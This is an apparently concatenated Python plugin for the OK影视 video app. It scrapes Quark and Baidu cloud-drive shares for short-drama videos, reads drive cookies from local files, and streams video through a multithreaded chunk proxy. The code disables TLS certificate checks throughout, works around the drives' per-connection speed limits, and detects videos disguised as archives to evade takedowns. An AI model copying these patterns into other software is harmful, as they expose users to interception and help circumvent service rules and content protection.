        if not r or not r.get("vod_play_from"):
            continue
        froms.append(r["vod_play_from"])
        urls.append(r["vod_play_url"])
        if not vod.get("vod_name"):
            vod["vod_name"] = r.get("vod_name") or name
        vod["vod_content"] = ((vod.get("vod_content") or "") + "\n" +
                              (r.get("vod_content") or "")).strip()
    if froms:
        # 对齐玩偶4k：详情只放原始选集，不注入元数据、不建预取索引、不预嵌入 _emb。
        # 播放一律点播时现场解析注册全新 sid（见 _play_impl），
        # 避免详情一次性注册上百集 sid 超出代理上限(96)被淘汰 → 播 404。
        vod["vod_play_from"] = "$$$".join(froms)
        vod["vod_play_url"] = "$$$".join(urls)
        _detail_cache_set(name, vod)
    else:
        vod["vod_content"] = ((vod.get("vod_content") or "") +
                              "\n\n抓到 %d 条链接但都没解析出视频。%s\n"
                              "多半是链接失效 / 需要提取码 / 没填对应网盘 Cookie。"
                              % (len(qs) + len(bs), "；".join(notes))).strip()
        vod["vod_play_from"] = ""
        vod["vod_play_url"] = ""
    return {"list": [vod]}


def _play_uncached(info):
    """真正联网换取直链（原 play 的解析逻辑），供首次播放与后台预取共用。"""
    pan = info.get("pan") or ""
    try:
        if pan == "quark":
            return jloads(quark_get().play_from_info(info), {})
        if pan == "baidu":
            return jloads(baidu_get().play_from_info(info), {})
        if info.get("share_fid_token"):
            return jloads(quark_get().play_from_info(info), {})
        if info.get("shareId"):
            return jloads(baidu_get().play_from_info(info), {})
    except Exception as e:
        log(SITE_TAG, "play fail", str(e)[:160])
        return {"parse": 0, "url": "", "error": str(e)[:200]}
    return {"parse": 0, "url": "", "error": "不认识的播放参数"}


def _play_impl(flag=None, id=None, vipFlags=None, *a, **kw):
    if id is None and a:
        id = a[0]
    info = jloads(id, None) if isinstance(id, str) else (id or {})
    if not isinstance(info, dict):
        return {"parse": 0, "url": "", "error": "无效的播放参数"}
    # 对齐玩偶4k：点播时现场解析注册全新 sid，不读详情预嵌入的 _emb、不读链接缓存。
    # 详情一次性注册上百集 sid 会超出代理上限(96)被淘汰，旧 sid 导致播放 404。
    r = _play_uncached(info)
    return r if isinstance(r, dict) else {"parse": 0, "url": "", "error": "播放解析失败"}



# ---- [RAR5屏蔽] 包装 play：统一把哨兵转成明确提示（覆盖所有返回分支） ----
def play(flag=None, id=None, vipFlags=None, *a, **kw):
    _r = _play_impl(flag, id, vipFlags, *a, **kw)
    try:
        if isinstance(_r, str):
            if _RAR5_SENTINEL in _r:
                return jdumps({"parse": 0, "url": "", "error": _RAR5_TIP})
            return _r
        if isinstance(_r, dict):
            if _RAR5_SENTINEL in str(_r.get("url") or ""):
                return {"parse": 0, "url": "", "error": _RAR5_TIP}
            _emb = _r.get("_emb")
            if isinstance(_emb, dict) and _RAR5_SENTINEL in str(_emb.get("url") or ""):
                return {"parse": 0, "url": "", "error": _RAR5_TIP}
            return _r
        return _r
    except Exception:
        return _r

def proxy(params=None):
    return mt_proxy_handle(params)


def _jd(x):
    """内部函数返回 JSON 字符串 -> dict；已是 dict 则原样。"""
    if isinstance(x, dict):
        return x
    if isinstance(x, str):
        try:
            return jloads(x, {})
        except Exception:
            return {}
    return {}


# =====================================================================
# OK影视 标准 Spider 外壳（模板3.py 结构）
# 继承 base.spider.Spider；所有方法返回 dict；驱动逻辑复用上面的静态函数。
# =====================================================================

def _init_pan_cookies(ext):
    """从 网盘ck.json / ext 读取夸克、百度 Cookie（去掉 UC）。"""
    ck_map = {}
    for _ckp in (os.path.join(_BASE_DIR, "网盘ck.json"), "/sdcard/网盘ck.json",
                 "/storage/emulated/0/网盘ck.json"):
        try:
            if os.path.isfile(_ckp):
                with open(_ckp, encoding="utf-8") as _ckf:
                    _ckd = json.load(_ckf) or {}
                if isinstance(_ckd, dict):
                    ck_map.update(_ckd)
        except Exception:
            pass
    ck_file = (ext.get("ck_file") or ext.get("ckjson") or ext.get("ck")
               or ext.get("cookie_file") or "")
    if ck_file:
        txt = read_ext_value(ck_file)
        if txt and txt.lstrip().startswith("{"):
            parsed = jloads(txt, None)
            if isinstance(parsed, dict):
                ck_map.update(parsed)
    qck = ck_map.get("quarkck") or ck_map.get("quark") or read_ext_value(ext.get("quarkck") or ext.get("quarkcookie"))
    bck = ck_map.get("baiduck") or ck_map.get("baidu") or read_ext_value(ext.get("baiduck") or ext.get("baiducookie"))
    buid = (ck_map.get("userId") or ck_map.get("userid") or ck_map.get("baidu_userid")
            or ck_map.get("baidu_uk") or ck_map.get("baiduserid")
            or read_ext_value(ext.get("userId") or ext.get("baidu_userid")
                              or ext.get("baidu_uk") or ext.get("baiduserid") or ""))
    if qck:
        quark_get().set_cookie(qck)
    if bck:
        baidu_get().set_cookie(bck)
    if buid:
        kv_set("baidu_userid", str(buid).strip())
    log(SITE_TAG, "init  夸克:%s 百度:%s(免登录可播)"
        % ("已配置" if qck else "游客", "已配置" if bck else "需CK"))


# ==================== 内嵌: 新短剧 ====================# -*- coding: utf-8 -*-
# OK影视专用爬虫插件 | 基于 base.spider | 短剧资源搜索 duanjuso.online
# 网盘驱动（夸克全套 + 百度全套）原样提取自「木偶4k」，已剔除 UC。
# 站点层改为对接 duanjuso.online 的 JSON API；榜单无链接时用剧名回查 search。
# 百度 dlink 走「无限」签名直取 + 本地多线程分片代理；夸克优先免登录游客直链。
# -*- coding: utf-8 -*-
# OK影视专用爬虫插件 | 基于 base.spider | 木偶4k 网盘采集源
# 扁平化单文件版：夸克/UC/百度 三个网盘驱动 + 多线程分片代理 + CK 相对路径读取。
# 全部为真实静态代码（无 exec / 无内联字符串模块），功能与原「木偶4k_多线程版.py」完全一致。
# 百度链路对齐 CWP jar「无限」模式：share/list 签名直取 dlink（不转存、不删副本），
#       配合本地 multithreading 分片代理（chunk=512 / thread=16，type=2 语义）。

import os 
import re 
import sys 
import json 
import time 
import threading 
import gzip 
import zlib 
import ssl 
import hashlib 
import random 
import urllib .error 
import urllib .parse 
import urllib .request 
from concurrent .futures import ThreadPoolExecutor 

# OK影视内置 requests；缺失时公共底座自动降级 urllib
try :
    import requests as _requests 
    try :
        _requests .packages .urllib3 .disable_warnings ()
    except Exception :
        pass 
except Exception :
    _requests =None 

    # OK影视要求 class Spider(BaseSpider)；独立测试环境无该模块时给一个空基类
try :
    sys .path .append ('..')
    from base .spider import Spider as _BaseSpider 
except Exception :
    class _BaseSpider (object ):
        def init (self ,extend =""):
            pass 


            # =====================================================================
            # 公共底座（对应原 pan_base 内联模块）
            # =====================================================================
xd_UA_PC =("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
"(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36")

xd_CTX =ssl .create_default_context ()
xd_CTX .check_hostname =False 
xd_CTX .verify_mode =ssl .CERT_NONE 

xd_DEBUG =True 


def xd_log (*a ):
    if not xd_DEBUG :
        return 
    _line ="[pan] "+" ".join (str (x )[:400 ]for x in a )
    try :
        print (_line )
    except Exception :
        pass 

try :
    _BASE_DIR =os .path .dirname (os .path .abspath (__file__ ))
except NameError :
    _BASE_DIR ="."
    # 日志不再写本地文件，log() 仅 print 到 logcat。
xd_LOG_FILE =None 

xd_CACHE_FILE =os .path .join (_BASE_DIR ,".pan_cache.json")
xd_MEM =None 


def xd_load_cache ():
    global xd_MEM 
    if xd_MEM is None :
        try :
            with open (xd_CACHE_FILE ,encoding ="utf-8")as f :
                xd_MEM =json .load (f )
        except Exception :
            xd_MEM ={}
    return xd_MEM 


def xd_kv_set (key ,val ):
    c =xd_load_cache ()
    c [key ]=val 
    try :
        with open (xd_CACHE_FILE ,"w",encoding ="utf-8")as f :
            json .dump (c ,f )
    except Exception :
        pass 


def xd_kv_get (key ,default =""):
    return xd_load_cache ().get (key ,default )


def xd_md5_hex (s ):
    if isinstance (s ,str ):
        s =s .encode ("utf-8")
    return hashlib .md5 (s ).hexdigest ()


def xd_sha256_hex (s ):
    if isinstance (s ,str ):
        s =s .encode ("utf-8")
    return hashlib .sha256 (s ).hexdigest ()


def xd_jloads (s ,default =None ):
    if isinstance (s ,(dict ,list )):
        return s 
    if not isinstance (s ,str ):
        return default 
    try :
        return json .loads (s )
    except Exception :
        return default 


def xd_jdumps (o ):
    return json .dumps (o ,ensure_ascii =False )


def xd_to_query (obj ):
    parts =[]
    for k ,v in obj .items ():
        if v is None :
            continue 
        parts .append ("%s=%s"%(k ,urllib .parse .quote (str (v ),safe ="")))
    return "&".join (parts )


class xd_Resp (object ):
    __slots__ =("code","content","headers","url")

    def __init__ (self ,code ,content ,headers ,url =""):
        self .code =code 
        self .content =content 
        self .headers =headers 
        self .url =url 

    def json (self ,default =None ):
        return xd_jloads (self .content ,default )

    def __repr__ (self ):
        return "<Resp %s %s>"%(self .code ,(self .content or "")[:80 ])


        # 连接池会话：复用 TCP/TLS 连接，解决播放卡顿（每次请求重新握手很慢）
try :
    _Session =_requests .Session ()if _requests is not None else None 
    if _Session is not None :
        _Session .verify =False 
except Exception :
    _Session =None 


try :
    import threading as _threading 
    _tls =_threading .local ()
    _HAS_REQUESTS =_requests is not None 
except Exception :
    _tls =None 
    _HAS_REQUESTS =False 


def xd_get_session ():
    if not _HAS_REQUESTS or _tls is None :
        return None 
    sess =getattr (_tls ,"session",None )
    if sess is None :
        try :
            sess =_requests .Session ()
            sess .verify =False 
        except Exception :
            sess =None 
        _tls .session =sess 
    return sess 

def xd_get_session ():
    if not _HAS_REQUESTS or _tls is None :
        return None 
    sess =getattr (_tls ,"session",None )
    if sess is None :
        try :
            sess =_requests .Session ()
            sess .verify =False 
        except Exception :
            sess =None 
        _tls .session =sess 
    return sess 

def xd_http (url ,method ="GET",headers =None ,body =None ,data =None ,
timeout =25 ,retry =1 ,raw =False ,allow_redirects =True ):
    """统一请求。data= 等价于原 js 的 data（自动 JSON 序列化）。
    allow_redirects=False 时不跟随 302，用于读取 Location 头（百度 dlink 取直链）。
    优先用 requests.Session（连接复用/更快）；不可用时降级 urllib。"""
    if data is not None and body is None :
        body =data 
    h ={}
    if headers :
        for k ,v in headers .items ():
            if v is not None :
                h [k ]=v 
    if _Session is not None :
        kw ={}
        if body is not None :
            if isinstance (body ,(dict ,list )):
                kw ["json"]=body 
            else :
                if not any (k .lower ()=="content-type"for k in h ):
                    h ["Content-Type"]="application/json"
                kw ["data"]=body 
        last =None 
        for _ in range (max (1 ,retry +1 )):
            try :
                r =_Session .request (method .upper (),url ,headers =h ,timeout =timeout ,
                allow_redirects =allow_redirects ,**kw )
                content =r .content 
                hs ={k .lower ():v for k ,v in r .headers .items ()}
                if raw :
                    return xd_Resp (r .status_code ,content ,hs ,getattr (r ,"url",url ))
                try :
                    text =content .decode ("utf-8")
                except Exception :
                    text =content .decode ("utf-8","ignore")
                return xd_Resp (r .status_code ,text ,hs ,getattr (r ,"url",url ))
            except Exception as e :
                last =e 
        xd_log ("http fail(requests)",url [:120 ],last )
        return xd_Resp (0 ,"",{},url )
        # 降级：urllib
    if body is not None :
        if isinstance (body ,(dict ,list )):
            body =xd_jdumps (body )
            if not any (k .lower ()=="content-type"for k in h ):
                h ["Content-Type"]="application/json"
        if isinstance (body ,str ):
            body =body .encode ("utf-8")
    xd_req =urllib .request .Request (url ,data =body ,
    headers =dict ({"User-Agent":xd_UA_PC ,"Accept":"*/*"},**h ),
    method =method .upper ())
    last =None 
    for _ in range (max (1 ,retry +1 )):
        try :
            if allow_redirects :
                _opener =urllib .request .build_opener ()
            else :
                _opener =urllib .request .build_opener (xd_NoRedirect ())
            with _opener .open (xd_req ,timeout =timeout ,context =xd_CTX )as r :
                content =r .read ()
                enc =(r .headers .get ("Content-Encoding")or "").lower ()
                if enc =="gzip":
                    try :
                        content =gzip .decompress (content )
                    except Exception :
                        pass 
                elif enc =="deflate":
                    try :
                        content =zlib .decompress (content )
                    except Exception :
                        pass 
                hs ={k .lower ():v for k ,v in r .headers .items ()}
                if raw :
                    return xd_Resp (r .status ,content ,hs ,url )
                try :
                    text =content .decode ("utf-8")
                except Exception :
                    text =content .decode ("utf-8","ignore")
                return xd_Resp (r .status ,text ,hs ,url )
        except urllib .error .HTTPError as e :
            try :
                txt =e .read ()
                enc =(e .headers .get ("Content-Encoding")or "").lower ()
                if enc =="gzip":
                    txt =gzip .decompress (txt )
                txt =txt .decode ("utf-8","ignore")
            except Exception :
                txt =""
            hs ={k .lower ():v for k ,v in (e .headers or {}).items ()}
            return xd_Resp (e .code ,txt ,hs ,url )
        except Exception as e :
            last =e 
    xd_log ("http fail(urllib)",url [:120 ],last )
    return xd_Resp (0 ,"",{},url )


def xd_http_stream (url ,headers =None ,max_bytes =0 ,timeout =30 ,allow_redirects =True ):
    """流式读取，最多读 max_bytes 字节即停止（<=0 不限制）。
    探测/首包专用：即使源站忽略 Range 返回整文件，也绝不把整个文件读进内存，
    从根上杜绝「光跑流量没画面」。返回 Resp(code, bytes, headers, final_url)。"""
    h ={}
    if headers :
        for k ,v in headers .items ():
            if v is not None :
                h [k ]=v 
                # 关键修复(卡顿根因)：用线程本地持久 Session 而非模块级 _requests.get()。
                # 模块级 get() 每次调用都新建连接、用完即关 → 每个分片一次全新 TCP+TLS 握手，
                # 一批 32 片就是 32 次握手，每批都付，这是"参数怎么调都卡"的固定开销。
                # _get_session() 是线程本地 Session，配合常驻线程池，worker 线程长期存活，
                # 同一连接可跨分片、跨请求复用，握手次数从"每片一次"降到"每线程一次"。
    _sess =xd_get_session ()
    if _sess is not None :
        try :
            r =_sess .get (url ,headers =h ,timeout =timeout ,stream =True ,
            allow_redirects =allow_redirects )
            hs ={k .lower ():v for k ,v in r .headers .items ()}
            buf =bytearray ()
            try :
                cs =min (65536 ,max (1 ,max_bytes ))if max_bytes >0 else 65536 
                for chunk in r .iter_content (cs ):
                    if not chunk :
                        continue 
                    buf .extend (chunk )
                    if max_bytes >0 and len (buf )>=max_bytes :
                        break 
            finally :
                try :
                    r .close ()
                except Exception :
                    pass 
            return xd_Resp (r .status_code ,bytes (buf ),hs ,getattr (r ,"url",url ))
        except Exception as e :
            xd_log ("http_stream fail(session)",url [:120 ],e )
            return xd_Resp (0 ,b"",{},url )
    xd_req =urllib .request .Request (url ,
    headers =dict ({"User-Agent":xd_UA_PC ,"Accept":"*/*"},**h ),
    method ="GET")
    try :
        opener =urllib .request .build_opener ()if allow_redirects else urllib .request .build_opener (xd_NoRedirect ())
        with opener .open (xd_req ,timeout =timeout ,context =xd_CTX )as r :
            hs ={k .lower ():v for k ,v in r .headers .items ()}
            body =r .read (max_bytes )if max_bytes >0 else r .read ()
            return xd_Resp (r .status ,body ,hs ,getattr (r ,"url",url ))
    except urllib .error .HTTPError as e :
        hs ={k .lower ():v for k ,v in (e .headers or {}).items ()}
        body =e .read (max_bytes )if max_bytes >0 else e .read ()
        return xd_Resp (e .code ,body ,hs ,getattr (e ,"url",url ))
    except Exception as e :
        xd_log ("http_stream fail(urllib)",url [:120 ],e )
        return xd_Resp (0 ,b"",{},url )

class xd_NoRedirect (urllib .request .HTTPRedirectHandler ):
    def redirect_request (self ,xd_req ,fp ,code ,msg ,headers ,newurl ):
        return None 


def xd_req (url ,**kw ):
    return xd_http (url ,**kw )


    # ------------------------------------------------------------------ 视频判定
xd_VIDEO_EXT =re .compile (r"\.(mp4|mkv|avi|mov|flv|wmv|ts|m2ts|m3u8|rmvb|webm|mpg|mpeg|iso)$",re .I )
xd_MUSIC_EXT =re .compile (r"\.(mp3|flac|wav|aac|m4a|ape|ogg)$",re .I )


def xd_is_video (name ):
    return bool (xd_VIDEO_EXT .search (name or ""))


xd_MASK_EXT =re .compile (r"\.(7z|rar|zip|tar|gz|tgz|bz2|xz)$",re .I )
xd_EP_ANY =re .compile (r"(?:S\d{1,2}E)?\d{1,4}|第\d{1,4}[集话期]",re .I )
xd_MASK_SIZE_MAX =8 *1024 **3 # 单集视频上限 8GB；更大的 .zip 多为真合集压缩包


def xd_is_masked_video (name ,size =0 ):
    """判断压缩包后缀文件是否为「防和谐伪装的单集视频」。
    带集数命名(201 4K.7z/第05集.rar)或体积落在单集视频区间(200MB~8GB)即视为视频；
    超大文件(如 12GB 的 001-019.zip)是真正的合集压缩包，排除。"""
    n =name or ""
    if not xd_MASK_EXT .search (n ):
        return False 
    try :
        sz =int (size or 0 )
    except Exception :
        sz =0 
    has_ep =bool (re .search (r"\d{1,4}",n ))and bool (xd_EP_ANY .search (n ))
    if has_ep :
        return not (sz >xd_MASK_SIZE_MAX )
    return bool (sz and 200 *1024 **2 <=sz <=xd_MASK_SIZE_MAX )


def xd_is_video_or_music (name ,size =0 ):
    if xd_VIDEO_EXT .search (name or "")or xd_MUSIC_EXT .search (name or ""):
        return True 
    return xd_is_masked_video (name ,size )


xd_EP_PAT =re .compile (r"(?:S(\d{1,2}))?[Ee](\d{1,4})|第(\d{1,4})[集话期]|(\d{1,4})\.(?:mp4|mkv|avi|ts|m3u8|mp3|m4a|flac|aac|wav|7z|rar|zip|tar|gz|tgz|bz2|xz)",re .I )


def xd_ep_key (name ):
    m =xd_EP_PAT .search (name or "")
    if m :
        if m .group (1 )or m .group (2 ):
            return (int (m .group (1 )or 0 ),int (m .group (2 )))
        if m .group (3 ):
            return (0 ,int (m .group (3 )))
        if m .group (4 ):
            ep =int (m .group (4 ))
            # 纯数字文件名：1080/720/480/2160 是分辨率不是集数；超过 500 也基本不是集数
            if ep in (480 ,720 ,1080 ,2160 )or ep >500 :
                return (0 ,0 )
            return (0 ,ep )
            # 防和谐命名「201 4K.7z」「231 4K V2.rar」：集数在开头，与后缀隔着 4K/分辨率/版本
            # 兼容本站常见命名：'10-.高码率.mp4'（集数后跟 - 或 . 再接码率）、
            # '01~.mp4'、'10 高码率' 等：在原"分辨率/版本/分隔符"候选基础上，
            # 扩展支持 - ~ ～ 空格 及中文描述开头。保留分辨率作为整体候选排在前面，
            # 使 '4K.mp4' 不会被拆成集数 4（分辨率必须整段跟在数字后才匹配）。
    lead =re .match (r"^\s*(\d{1,4})(?!\d)\s*(?:4K|1080[Pp]?|720[Pp]?|2160[Pp]?|V\d|[.\-_~～ \u4e00-\u9fa5]|$)",
    name or "",re .I )
    if lead :
        ep =int (lead .group (1 ))
        if ep not in (480 ,720 ,1080 ,2160 )and ep <=500 :
            return (0 ,ep )
    return (0 ,0 )


def xd_sort_video_list (lst ,name_key ="file_name"):
    """剧集智能排序：
    - 先按「画质版本」分组(普通版 01..09 连续，4K版 01..09 连续)，组内季+集升序；
    - 若某个画质占>=70%(说明只是命名不统一、并非真多版本)，则忽略版本、纯按集数升序；
    - 认不出集数的排最后保持原序。
    """
    if not lst :
        return []
    _vidext =r"\.(mp4|mkv|avi|mov|flv|wmv|ts|m2ts|m3u8|rmvb|webm|mpg|mpeg|iso)$"
    def _sig (n ):
        b =re .sub (_vidext ,"",n or "",flags =re .I )
        b =re .sub (r"^\s*(?:[Ss]\d{1,2}[Ee])?\s*\d{1,4}\s*[集话期]?[\s._\-~～]*","",b )
        b =re .sub (r"^第\s*\d{1,4}\s*[集话期][\s._\-~～]*","",b )
        b =re .sub (r"[\s._\-~～]","",b ).lower ()
        # 去掉「临时/tmp」等噪音，只保留画质标识(4k/1080p...)
        b =re .sub (r"临时|tmp|temp|修复版?","",b )
        return b 
    items =[]
    for i ,v in enumerate (lst ):
        n =v .get (name_key )or v .get ("file_name")or v .get ("name")or ""
        k =xd_norm_ep_key (n )
        items .append ((i ,v ,k ,_sig (n )))
        # 统计有集号文件的画质分布：某画质>=70% 视为命名噪音，退化为纯集数排序
    sigs =[s for _ ,_ ,k ,s in items if k [1 ]>0 ]
    dominant =False 
    if sigs :
        from collections import Counter 
        dominant =Counter (sigs ).most_common (1 )[0 ][1 ]/len (sigs )>=0.7 
    out =[]
    for i ,v ,k ,sig in items :
        use_sig =""if dominant else sig 
        if not k [1 ]:
            rank =(1 ,use_sig ,0 ,0 ,i )
        else :
            rank =(0 ,use_sig ,k [0 ],k [1 ],i )
        out .append ((rank ,v ))
    out .sort (key =lambda x :x [0 ])
    return [x [1 ]for x in out ]


def xd_norm_ep_key (name ):
    """归一化集数 key：保留季号，纯数字占位默认归到第 1 季。
    01.mp4(0,1) 与 S01E01(1,1) 都归到 (1,1) 视为同一集；
    S02E01(2,1) 保留季号，不会被误删。"""
    sea ,ep =xd_ep_key (name )
    if not ep :
        return (0 ,0 )
    return (sea if sea else 1 ,ep )


def xd_dedup_videos (lst ,name_key ="file_name"):
    """同一集去重并按集号升序（修复夸克/百度选集混乱 + 播放转圈）：
    - 只按「季+集号」分组：同集多版本只留一个，优先「可稳定播放」的版本；
    - 版本优先级：普通mp4/mkv > 4K/高码率 > iso / 4K60帧极清（后两者易转圈/0KB/s）；
      同优先级内取体积较大者(画质更高)。
    - 认不出集号的(宣传片/花絮)沉底，按清洗文件名去重；
    - 片头/片尾/op/ed 等按文件名精确过滤，不误伤正片。
    """
    if not lst :
        return []
        # 过滤片头/片尾：这些不是正片，按文件名精确识别，避免误伤正片
    def _is_extra (n ):
        b =re .sub (r"\.(mp4|mkv|avi|mov|flv|wmv|ts|m2ts|m3u8|rmvb|webm|mpg|mpeg|iso|mp3|m4a|flac|aac|wav|7z|rar|zip|tar|gz|tgz|bz2|xz)$","",n or "",flags =re .I )
        b =re .sub (r"[\s._\-()\[\]【】]","",b ).lower ()
        return b in ("片头","片尾","op","ed","preview","sample","预告","花絮")
    lst =[v for v in lst if not _is_extra (v .get (name_key )or v .get ("file_name")or v .get ("name")or "")]

    def _quality (v ):
        n =(v .get (name_key )or v .get ("file_name")or v .get ("name")or "").lower ()
        try :
            sz =int (v .get ("size")or 0 )
        except Exception :
            sz =0 
        bad_iso =n .endswith (".iso")
        bad_60 =bool (re .search (r"60帧|60fps|极清",n ))
        # 优先级：普通(2) > 4K/高码率(1) > iso/60帧极清(0)；同级取体积大者
        tier =0 if (bad_iso or bad_60 )else (1 if re .search (r"4k|高码率|超清|2160",n )else 2 )
        return (tier ,sz )

    best ={}
    order =[]
    for i ,v in enumerate (lst ):
        n =v .get (name_key )or v .get ("file_name")or v .get ("name")or ""
        k =xd_norm_ep_key (n )
        if k and k [1 ]>0 :
            grp =("ep",k [0 ],k [1 ])# 季+集号，同集归一
        else :
            grp =("nm",re .sub (r"[\s._\-]","",n ).lower ())# 认不出集号：按名去重，沉底
        q =_quality (v )
        if grp not in best :
            best [grp ]=(q ,i ,v )
            order .append (grp )
        elif q >best [grp ][0 ]:
            best [grp ]=(q ,i ,v )
    out =[best [g ][2 ]for g in order ]
    # 季+集号升序；认不出集号的(grp[0]=="nm")沉底并保持相对原序
    def _rank (v ):
        n =v .get (name_key )or v .get ("file_name")or v .get ("name")or ""
        k =xd_norm_ep_key (n )
        return (1 ,0 ,0 )if not (k and k [1 ]>0 )else (0 ,k [0 ],k [1 ])
    out .sort (key =_rank )
    return out 


def xd_clean_ep_label (name ):
    """生成干净的选集名：认出集数→「第NN集」；认不出→清洗技术噪音后截短。"""
    raw =name or ""
    # 先修 HTML 实体残留（39;s.Story 实为 &#39;s.Story → 's.Story）
    s =(raw .replace ("&#39;","'").replace ("&39;","'").replace ("&apos;","'")
    .replace ("&quot;",'"').replace ("&amp;","&").replace ("&nbsp;"," "))
    s =re .sub (r"\b39;(?=[A-Za-z])","",s )
    s =re .sub (r"\.(mp4|mkv|avi|mov|flv|wmv|ts|m2ts|rmvb|webm|mpg|mpeg|iso|mp3|m4a|flac|aac|wav|7z|rar|zip|tar|gz|tgz|bz2|xz)$","",s ,flags =re .I )

    s =re .sub (r"[\[\]【】]"," ",s )
    # 优先识别集数：先把 x264/x265/H264/H265 等编码替换掉，避免被当成「第264集」
    safe_raw =re .sub (r"(?:[xXhH]\.?26[45]|HEVC|AVC)"," ",raw )
    sea ,ep =xd_ep_key (safe_raw )
    if ep :
        if sea :
            return "S%02dE%02d"%(sea ,ep )if sea >1 else "第%02d集"%ep 
        return "第%02d集"%ep 
        # 认不出集数：去掉分辨率/编码/发布组等技术字段，截短
    s =re .sub (r"(?:\d{3,4}[pP]|2160|1080|720|480|4K|WEB[- ]?DL|WEB|H\.?26[45]|x26[45]|HEVC|AAC|HDR|DV|10bit|BluRay|Giant|Force|ATV|[A-Za-z]{2,4}TV)"," ",s ,flags =re .I )
    s =re .sub (r"[._]{2,}"," ",s )
    s =re .sub (r"\s+"," ",s ).strip (" ._-")
    return (s [:22 ]or "视频")


def xd_fmt_size (n ):
    try :
        n =float (n )
    except Exception :
        return ""
    for u in ("B","KB","MB","GB","TB"):
        if n <1024 :
            return ("%.1f%s"%(n ,u ))if u !="B"else ("%d%s"%(n ,u ))
        n /=1024.0 
    return "%.1fPB"%n 


def xd_fmt_video_name (name ,size =None ):
    label =xd_clean_ep_label (name )
    if size :
        return "%s (%s)"%(label ,xd_fmt_size (size ))
    return label 


def xd_is_url_like (v ):
    if not isinstance (v ,str ):
        return False 
    s =v .strip ()
    return (s .startswith ("http://")or s .startswith ("https://")
    or s .startswith ("./")or s .startswith ("../")
    or s .startswith ("file://")or s .endswith (".txt")or s .endswith (".json"))


    # ------------------------------------------------------------------ CK 文件相对路径读取
def xd_ck_candidate_paths (v ):
    """把一个路径展开成多个候选路径（兼容 OK影视/chaquopy 的常见目录）。
    脚本常在 ./app/ 子目录，而 CK 文件可能在兄弟目录 ./yule/，
    所以除脚本目录外，还要向上遍历父目录、以及 cwd 的父目录。"""
    s =str (v ).strip ()
    out =[]
    if s .startswith ("file://"):
        s =s [7 :]
    if os .path .isabs (s ):
        return [s ]
    bases =[]

    def _add (b ):
        if b and b not in bases :
            bases .append (b )

    try :
        b =os .path .abspath (_BASE_DIR )
        for _ in range (6 ):
            _add (b )
            parent =os .path .dirname (b )
            if not parent or parent ==b :
                break 
            b =parent 
    except Exception :
        pass 
    try :
        cwd =os .getcwd ()
        for _ in range (4 ):
            _add (cwd )
            parent =os .path .dirname (cwd )
            if not parent or parent ==cwd :
                break 
            cwd =parent 
    except Exception :
        pass 
    _add (".")
    for d in ("/sdcard","/sdcard/Download","/storage/emulated/0",
    "/storage/emulated/0/Download"):
        _add (d )
    for b in bases :
        out .append (os .path .normpath (os .path .join (b ,s )))
    seen =set ()
    uniq =[]
    for p in out :
        if p not in seen :
            seen .add (p )
            uniq .append (p )
    return uniq 


def xd_read_local_file (v ):
    """尝试按本地文件读取 v，成功返回文本，失败返回 None。"""
    s =str (v ).strip ()
    if not s or "\n"in s or len (s )>512 :
        return None 
    looks_path =(s .endswith (".json")or s .endswith (".txt")or s .endswith (".ck")
    or s .startswith ("/")or s .startswith ("./")or s .startswith ("../")
    or s .startswith ("file://"))
    if not looks_path :
        return None 
    tried =[]
    for p in xd_ck_candidate_paths (s ):
        tried .append (p )
        try :
            if os .path .isfile (p ):
                with open (p ,encoding ="utf-8",errors ="ignore")as f :
                    return f .read ().strip ()
        except Exception :
            continue 
    try :
        xd_log ("CK文件未找到，已尝试:"," | ".join (tried [:12 ]))
    except Exception :
        pass 
    return None 


def xd_read_site_value (v ):
    """站点域名专用解析：域名原样返回，绝不当成远程内容 URL 去下载。
    仅当值是本地文件路径（.txt/.json/ 开头）时读取文件内容（支持多个域名写在文件里）。"""
    if v is None :
        return ""
    if isinstance (v ,(dict ,list )):
        return xd_jdumps (v )
    if not isinstance (v ,str ):
        return str (v )
    s =v .strip ()
    # 只有"看起来是本地文件路径"才尝试读文件；http(s) 域名一律原样保留
    looks_path =(s .endswith (".json")or s .endswith (".txt")or s .endswith (".ck")
    or s .startswith ("./")or s .startswith ("../")or s .startswith ("file://")
    or (s .startswith ("/")and not s .startswith ("//")))
    if looks_path :
        local =xd_read_local_file (s )
        if local is not None :
            return local 
    return s 


def xd_read_ext_value (v ):
    """把 ext 里的一项解析成文本内容：本地文件 / 网络 URL / 直接内容。"""
    if v is None :
        return ""
    if isinstance (v ,(dict ,list )):
        return xd_jdumps (v )
    if not isinstance (v ,str ):
        return str (v )
    s =v .strip ()
    local =xd_read_local_file (s )
    if local is not None :
        return local 
    if xd_is_url_like (s )and (s .startswith ("http://")or s .startswith ("https://")):
        try :
            r =xd_http (s ,timeout =15 )
            return (r .content or "").strip ()
        except Exception :
            return ""
    return s 


    # =====================================================================
    # 多线程分片下载器（对齐 CWP 原版 merge/m/f，纯标准库实现）
    # 把网盘直链按 Range 切成 N 段，线程池并发下载后按序拼回，突破单连接限速。
    # 同时原生支持播放器 Range 拖动；限块保证边下边播、快速起播。
    # =====================================================================
xd_MT ={"thread":16 ,"chunk":128 ,"timeout":30 ,"max_block":8 ,
"direct":False ,"no_infinite":False ,"stream":False }

# [夸克线程可配置] 默认16不变；ext.quark_thread / quarkThread 可自定义(1~64)。
# 只作用于夸克线路；百度/迅雷各自用固定线程，不受此项影响。
xd_QUARK_THREAD =16 


def xd_set_quark_thread (n ):
    global xd_QUARK_THREAD 
    try :
        if n is not None and str (n ).strip ()!="":
            xd_QUARK_THREAD =max (1 ,min (64 ,int (n )))
    except Exception :
        pass 
    return xd_QUARK_THREAD 


    # 播放器每块请求一次 → 线程/连接反复创建，叠加每片新建连接的握手开销 = 持续卡顿。
    # 改为模块级常驻池 + 线程本地 Session，worker 长期存活、连接跨分片跨请求复用。
xd_MT_POOL =None 
xd_MT_POOL_LOCK =_threading .Lock ()if _threading is not None else None 


def xd_get_mt_pool ():
    global xd_MT_POOL 
    if xd_MT_POOL is None and xd_MT_POOL_LOCK is not None :
        with xd_MT_POOL_LOCK :
            if xd_MT_POOL is None :
                xd_MT_POOL =ThreadPoolExecutor (max_workers =64 ,thread_name_prefix ="mtdl")
    return xd_MT_POOL 
    # 直链探测缓存：播放器边下边播每个分片都会调 mt_fetch，若每次都重新探测
    # bytes=0-0 会多一次网络往返(RTT)，几千个分片累积＝起播慢+播放卡顿。
    # 签名直链 URL 带 auth_key 每次播放唯一，用它做 key 天然隔离；TTL 覆盖有效期内同一播放。
